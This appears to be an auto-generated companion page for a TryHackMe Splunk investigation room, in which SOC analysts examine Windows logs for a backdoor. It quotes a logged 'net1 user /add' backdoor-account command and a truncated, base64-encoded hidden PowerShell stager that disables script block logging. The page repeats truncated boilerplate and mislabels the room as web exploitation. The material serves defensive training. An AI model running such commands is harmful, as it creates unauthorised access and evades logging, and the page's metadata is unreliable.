# Investigating with Splunk

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A042A79708218696`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Investigating with Splunk.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Investigating%20with%20Splunk.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

SOC Analyst Johny has observed some anomalous behaviours in the logs of a few windows machines. It looks like the adversary has access to some of these machines and successfully created some backdoor. His manager has asked him to pull those logs from suspected hosts and ingest them into Splunk for quick investigation. Our task as SOC Analyst is to examine the logs and identify the anomalies. To learn more about Splunk and how to investigate the logs, look at the rooms splunk101 and splunk201. Room Machine Before moving forward, deploy the machine. When you deploy the machine, it will be assigned an IP Machine IP: MACHINE_IP. You can visit this IP from the VPN or the Attackbox. The machine wi

## Concept

SOC Analyst Johny has observed some anomalous behaviours in the logs of a few windows machines. It looks like the adversary has access to some of these machines and successfully created some backdoor. His manager has asked him to pull those logs from suspected hosts and ingest them into Splunk for quick investigation. Our task as SOC Analyst is to examine the logs and identify the anomalies. To learn more about Splunk and how to investigate the logs, look at the rooms splunk101 and splunk201. Room Machine Before moving forward, deploy the machine. When you deploy the machine, it will be assigned an IP Machine IP: MACHINE_IP. You can visit this IP from the VPN or the Attackbox. The machine wi

## Objective

Reproduce the documented solution for Investigating with Splunk and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Investigating with Splunk
- Investigating with Splunk (command 2)

## Tools

cyberchef

## Phases

### analysis: Investigating with Splunk

SOC Analyst Johny has observed some anomalous behaviours in the logs of a few windows machines. It looks like the adversary has access to some of these machines and successfully created some backdoor. His manager has asked him to pull those logs from suspected hosts and ingest them into Splunk for quick investigation. Our task as SOC Analyst is to examine the logs and identify the anomalies. To learn more about Splunk and how to investigate the logs, look at the rooms splunk101 and splunk201. Ro

Documented artifact:
@version: 1
   AccountName: SYSTEM
   AccountType: User
   Category: Process Create (rule: ProcessCreate)
   Channel: Microsoft-Windows-Sysmon/Operational
   CommandLine: C:\windows\system32\net1 user /add A1berto paw0rd1
   Company: Microsoft Corporation
   CurrentDirectory: C:\windows\system32\
   Description: Net Command
   Domain: NT AUTHORITY
   EventID: 1
   EventReceivedTime: 2022-02-14 08:06:02
   EventTime: 2022-02-14 08:06:02
   EventType: INFO
   ExecutionProcessID: 3348
   FileVersion: 10.0.18362.997 (WinBuild.160101.0800)
   Hashes: SHA1=F926F9421606D1AAADAF798DB2B3A0BD3009A2C3,MD5=3315CF38117D3CCBAC0B40EECC633FBB,SHA256=195A557E92A631E29ECF789C360A99C0F5D2D1BECEA33153CCA60E63D04CEE01,IMPHASH=D115CDECBD7EB553182EAD3D45F5816C
   Hostname: Micheal.Beaven
   Image: C:\Windows\System32\net1.exe
   IntegrityLevel: High
   Keywords: -9223372036854776000
   LogonGuid: {83d0c8c3-5caa-5f5f-8616-550000000000}
   LogonId: 0x551686
   Message: Process Create:
Ru

### analysis: Investigating with Splunk (command 2)

SOC Analyst Johny has observed some anomalous behaviours in the logs of a few windows machines. It looks like the adversary has access to some of these machines and successfully created some backdoor. His manager has asked him to pull those logs from suspected hosts and ingest them into Splunk for quick investigation. Our task as SOC Analyst is to examine the logs and identify the anomalies. To learn more about Splunk and how to investigate the logs, look at the rooms splunk101 and splunk201. Ro

Documented artifact:
HostApplication=C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -noP -sta -w 1 -enc SQBGACgAJABQAFMAVgBlAHIAUwBJAG8AbgBUAGEAYgBMAGUALgBQAFMAVgBFAHIAUwBJAE8ATgAuAE0AYQBKAE8AUgAgAC0ARwBlACAAMwApAHsAJAAxADEAQgBEADgAPQBbAHIAZQBGAF0ALgBBAFMAcwBlAE0AYgBsAHkALgBHAGUAdABUAHkAUABFACgAJwBTAHkAcwB0AGUAbQAuAE0AYQBuAGEAZwBlAG0AZQBuAHQALgBBAHUAdABvAG0AYQB0AGkAbwBuAC4AVQB0AGkAbABzACcAKQAuACIARwBFAFQARgBJAGUAYABsAGQAIgAoACcAYwBhAGMAaABlAGQARwByAG8AdQBwAFAAbwBsAGkAYwB5AFMAZQB0AHQAaQBuAGcAcwAnACwAJwBOACcAKwAnAG8AbgBQAHUAYgBsAGkAYwAsAFMAdABhAHQAaQBjACcAKQA7AEkARgAoACQAMQAxAEIAZAA4ACkAewAkAEEAMQA4AEUAMQA9ACQAMQAxAEIARAA4AC4ARwBlAHQAVgBhAEwAVQBFACgAJABuAFUAbABMACkAOwBJAGYAKAAkAEEAMQA4AGUAMQBbACcAUwBjAHIAaQBwAHQAQgAnACsAJwBsAG8AYwBrAEwAbwBnAGcAaQBuAGcAJwBdACkAewAkAEEAMQA4AGUAMQBbACcAUwBjAHIAaQBwAHQAQgAnACsAJwBsAG8AYwBrAEwAbwBnAGcAaQBuAGcAJwBdAFsAJwBFAG4AYQBiAGwAZQBTAGMAcgBpAHAAdABCACcAKwAnAGwAbwBjAGsATABvAGcAZwBpAG4AZwAnAF0APQAwADsAJABhADEAOABlADEAWwAnAFMAYwByAGkAcAB0AEIAJwA

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Investigating with Splunk.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Investigating%20with%20Splunk.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
